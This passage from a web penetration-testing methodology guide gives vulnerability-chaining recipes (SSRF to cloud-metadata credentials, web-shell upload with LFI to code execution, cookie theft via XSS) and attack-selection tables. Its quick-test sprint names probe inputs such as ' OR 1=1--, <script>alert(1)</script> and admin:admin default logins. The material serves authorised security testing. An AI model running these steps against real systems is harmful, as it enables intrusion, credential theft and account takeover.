│  └─ Test: Whitelisted CDN has JSONP endpoints?              │
│  └─ 🔗 csp.md                                               │
│                                                              │
│  🟡 CSP BYPASS VIA SCRIPT GADGETS                            │
│  └─ Test: Legitimate scripts that can execute arbitrary JS │
│  └─ 🔗 csp.md                                               │
│                                                              │
│  🟡 UNSAFE-INLINE / UNSAFE-EVAL                              │
│  └─ Test: Inline script execution, eval() abuse             │
│  └─ 🔗 csp.md                                               │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

### 🟡 Path D: JavaScript-Heavy Application

```
┌─────────────────────────────────────────────────────────────┐
│    JAVASCRIPT-HEAVY APP → TEST FOR...                        │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🟡 DOM-BASED XSS                                            │
│  └─ Test: Sources (location.*, document.URL) → sinks       │
│  └─ 🔗 xss.md                                               │
│                                                              │
│  🟡 PROTOTYPE POLLUTION                                      │
│  └─ Test: __proto__ payloads in object merge operations    │
│  └─ 🔗 Prototype Pollution.md                               │
│                                                              │
│  🟡 CLIENT-SIDE DESERIALIZATION                              │
│  └─ Test: Malicious serialized objects in localStorage      │
│  └─ 🔗 Deserialization.md                                   │
│                                                              │
│  🟢 EXPOSED API KEYS IN JS                                   │
│  └─ Test: Search .js files for apiKey, token, secret        │
│  └─ 🔗 GitHub Security.md (similar techniques)              │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

## ⛓️ Phase 7: Chaining Vulnerabilities

> The highest-impact bugs come from chaining multiple vulnerabilities together.

### Common Vulnerability Chains

```
┌─────────────────────────────────────────────────────────────┐
│           VULNERABILITY CHAINING RECIPES                      │
└─────────────────────────────────────────────────────────────┘

RECIPE 1: XSS → Account Takeover
─────────────────────────────────────────────────────────────
  Open Redirect + XSS = Full Account Compromise
  
  Step 1: Find open redirect (Open Redirect.md)
  Step 2: Use redirect to bypass XSS input filters
  Step 3: Steal session cookies, OAuth tokens
  ─────────────────────────────────────────────────────────

RECIPE 2: SSRF → Internal Network Access
─────────────────────────────────────────────────────────────
  SSRF + Weak Internal Auth = Data Exfiltration
  
  Step 1: Find SSRF endpoint (SSRF.md)
  Step 2: Access cloud metadata (169.254.169.254)
  Step 3: Use IAM credentials for lateral movement
  ─────────────────────────────────────────────────────────

RECIPE 3: File Upload + LFI → RCE
─────────────────────────────────────────────────────────────
  Unrestricted Upload + Path Traversal = Remote Code Execution
  
  Step 1: Upload web shell as image (File Upload Vulns.md)
  Step 2: Find path (check response, predictable locations)
  Step 3: Include via LFI vulnerability (LFI and RFI.md)
  ─────────────────────────────────────────────────────────

RECIPE 4: CSRF + IDOR → Privilege Escalation
─────────────────────────────────────────────────────────────
  CSRF (state change) + IDOR (user's data) = Takeover
  
  Step 1: Find IDOR in profile update (IDOR.md)
  Step 2: Create CSRF PoC that targets the IDOR endpoint
  Step 3: Victim unknowingly updates their own data
  ─────────────────────────────────────────────────────────

RECIPE 5: CRLF + XSS → Cookie Theft
─────────────────────────────────────────────────────────────
  CRLF Injection + Reflected XSS = Session Hijacking
  
  Step 1: Inject CRLF to set new cookie (CRLF Injection.md)
  Step 2: Chain with XSS to exfiltrate original cookie
  Step 3: Use stolen cookie for session hijacking
  ─────────────────────────────────────────────────────────

RECIPE 6: Deserialization + SSRF → RCE
─────────────────────────────────────────────────────────────
  Unsafe Deserialization + Internal Service Access = RCE
  
  Step 1: Find deserialization endpoint (Deserialization.md)
  Step 2: Use gadget chain that triggers SSRF
  Step 3: Access internal RCE-vulnerable service
  ─────────────────────────────────────────────────────────

RECIPE 7: HTTP Smuggling + Cache Poisoning → Persistent XSS
─────────────────────────────────────────────────────────────
  Request Smuggling + Web Cache = Stored XSS for all users
  
  Step 1: Identify desync (HTTP Request Smuggling.md)
  Step 2: Poison cache with XSS payload
  Step 3: All visitors get XSS payload from cache
  ─────────────────────────────────────────────────────────
```

### Chaining Decision Tree

```
┌─────────────────────────────────────────────────────────────┐
│    YOU FOUND A SINGLE BUG. CAN YOU CHAIN IT?                │
└─────────────────────────────────────────────────────────────┘
                            │
                            ▼
                ┌─────────────────────┐
                │ What's the impact?  │
                └──────────┬──────────┘
                           │
        ┌──────────────────┼──────────────────┐
        ▼                  ▼                  ▼
┌───────────────┐  ┌───────────────┐  ┌───────────────┐
│ Low Impact    │  │ Medium        │  │ Already       │
│ (Reflected    │  │ (Stored XSS,  │  │ Critical      │
│  XSS, Info    │  │  CSRF, IDOR)  │  │ (RCE, SQLi)   │
│  Disclosure)  │  │               │  │               │
└───────┬───────┘  └───────┬───────┘  └───────┬───────┘
        │                  │                  │
        ▼                  ▼                  ▼
┌───────────────┐  ┌───────────────┐  ┌───────────────┐
│ CAN YOU:      │  │ CAN YOU:      │  │ CAN YOU:      │
│ • Redirect to │  │ • Escalate    │  │ • Pivot to    │
│   stored XSS? │  │   privileges? │  │   internal?   │
│ • Use in      │  │ • Chain with  │  │ • Access new  │
│   phishing?   │  │   CSRF?       │  │   targets?    │
│ • Pair with   │  │ • Combine     │  │ • Chain for   │
│   open redir? │  │   with LFI?   │  │   persistence?│
└───────┬───────┘  └───────┬───────┘  └───────┬───────┘
        │                  │                  │
        └──────────────────┼──────────────────┘
                           ▼
                ┌─────────────────────┐
                │ Chain identified?   │
                │ Report as single    │
                │ finding with chain  │
                │ PoC                 │
                └─────────────────────┘
```

---

## 📊 Quick Reference Matrix

### By Observation → Vulnerabilities

| I See... | Test For... | Methodology File |
|:---|:---|:---|
| Login form | SQLi, Brute Force, Session Fixation, NoSQLi | `SQL Injection.md`, `Bruteforcing.md` |
| Search bar | SQLi, XSS (reflected), SSTI, Command Injection | Multiple |
| Profile page | Stored XSS, IDOR, CSRF | `xss.md`, `IDOR.md`, `CSRF.md` |
| File upload | Unrestricted Upload, XXE, XSS via SVG | `File Upload Vulnerabilities.md`, `XXE.md` |
| URL parameter `?url=` | SSRF, Open Redirect, LFI | `SSRF.md`, `Open Redirect.md`, `LFI and RFI.md` |
| OAuth login | Redirect URI bypass, CSRF, State injection | `OAuth.md` |
| JWT in headers | Algorithm confusion, Signature bypass | `JWT.md` |
| GraphQL endpoint | Introspection, Batching, Depth attacks | `GraphQL.md` |
| API endpoints | IDOR, Mass assignment, Race condition | `IDOR.md`, `API Penetration.md` |
| Email functionality | Header injection, SSTI, SSRF in templates | `Email Attacks.md` |
| WebSocket | CSWSH, Message manipulation | `WebSocket Exploitation.md` |
| WAF/CDN | Bypass, Origin IP, Request Smuggling | `WAF.md`, `HTTP Request Smuggling.md` |
| Cache headers | Cache poisoning, Cache deception | `Web Cache Deception.md` |
| CORS headers | Origin reflection, Null origin | `CORS.md` |
| Iframes | Clickjacking, Tabnabbing | `Clickjacking.md`, `Tabnabbing.md` |
| CSP header | Bypass via CDN, Script gadgets | `csp.md` |
| `__proto__` in JS | Prototype pollution | `Prototype Pollution.md` |
| XML input | XXE, Billion laughs | `XXE Vulnerabilities.md` |
| Serialized objects | Insecure deserialization | `Deserialization.md` |
| Race-prone endpoint | Race condition | `Exploiting Race Conditions.md` |

### By Expected Impact

| Desired Impact | Target These Vulnerabilities |
|:---|:---|
| **RCE (Remote Code Execution)** | File Upload, SSTI, Deserialization, Command Injection, SQLi (xp_cmdshell) |
| **Data Exfiltration** | SQLi (UNION), XXE, SSRF (cloud metadata), IDOR |
| **Account Takeover** | XSS (session theft), CSRF (password change), JWT bypass, OAuth flaws |
| **Privilege Escalation** | IDOR, Mass Assignment, JWT claim manipulation, Prototype Pollution |
| **Internal Network Access** | SSRF, DNS Rebinding |
| **Denial of Service** | Billion laughs (XXE), GraphQL depth attacks, Race conditions |
| **Phishing Enablement** | Open Redirect, Tabnabbing, Clickjacking |
| **Persistent Access** | Web Shell, Web Cache Poisoning, Stored XSS |

---

## 🎯 One-Hour Testing Sprint

> When you have limited time, prioritize these checks:

### Minute 0-15: Quick Wins

| Action | Tool/Technique | Expected Time |
|:---|:---|:---|
| Check `robots.txt`, `sitemap.xml` | Browser | 30 seconds |
| Try default credentials | `admin:admin`, `test:test` | 1 minute |
| Check for `.git/`, `.env`, `.DS_Store` | Browser/curl | 2 minutes |
| Test `' OR 1=1--` on login | Manual | 2 minutes |
| Test `<script>alert(1)</script>` in search | Manual | 2 minutes |
| Check `Access-Control-Allow-Origin: *` | Burp/Debugger | 2 minutes |
| Look at JS files for API keys, endpoints | Browser DevTools | 5 minutes |

### Minute 15-35: Parameter Testing

| Action | Focus |
|:---|:---|
| Find all parameters (query, body, headers) | Burp/Gobuster |
| Test sequential IDs for IDOR | Manual/Burp Intruder |
| Test redirect-related parameters for Open Redirect | Manual |
| Test URL parameters for SSRF | Manual |
| Add `?debug=true`, `?test=true` | Curiosity-driven |

### Minute 35-60: Deep Dive

| Action | Focus |
|:---|:---|
| Pick the most promising input and go deep | Your instinct |
| Try bypass techniques from cheatsheets | `resources/cheatsheets/` |
| Chain any two findings together | Phase 7 above |
| Document everything for future reference | Your notes |

---
